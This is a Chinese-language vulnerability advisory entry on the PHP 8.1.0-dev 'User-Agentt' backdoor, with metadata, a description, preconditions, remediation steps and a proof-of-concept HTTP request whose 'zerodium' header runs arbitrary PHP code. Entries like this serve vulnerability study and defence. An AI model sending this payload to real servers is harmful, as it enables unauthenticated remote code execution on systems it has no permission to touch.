---
title: PHP 8.1.0-dev User-Agentt 后门导致远程代码执行漏洞
severity: critical
product: php
versions: 8.1.0-dev
ports: 8080
keywords: PHP-8.1-BACKDOOR, rce, 无需认证, PHP, php
entry: 发送带有后门触发头的请求
verified: false
sources: WgpSec AboutSecurity · Vuln/middleware/php/PHP-8.1-BACKDOOR.md
---

## 指纹

- PHP

## 漏洞描述

PHP 8.1.0-dev 版本在2021年3月28日被植入后门，当服务器存在该后门时，攻击者可以通过发送 User-Agentt 头（注意是两个t）执行任意代码。

## 影响版本

- PHP 8.1.0-dev

## 前置条件

- 无需认证
- 服务器使用被植入后门的 PHP 8.1.0-dev 版本

## 利用步骤

1. 发送带有后门触发头的请求

## Payload

```http
GET / HTTP/1.1
Host: target:8080
User-Agentt: zerodiumvar_dump(233*233);

```

## 验证方法

```bash
# 响应中会显示 var_dump 的输出
```

## 修复建议

1. 升级到官方PHP 8.1正式版
2. 检查服务器是否使用了被污染的PHP版本
3. 从可信来源重新安装PHP

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/middleware/php/PHP-8.1-BACKDOOR.md`
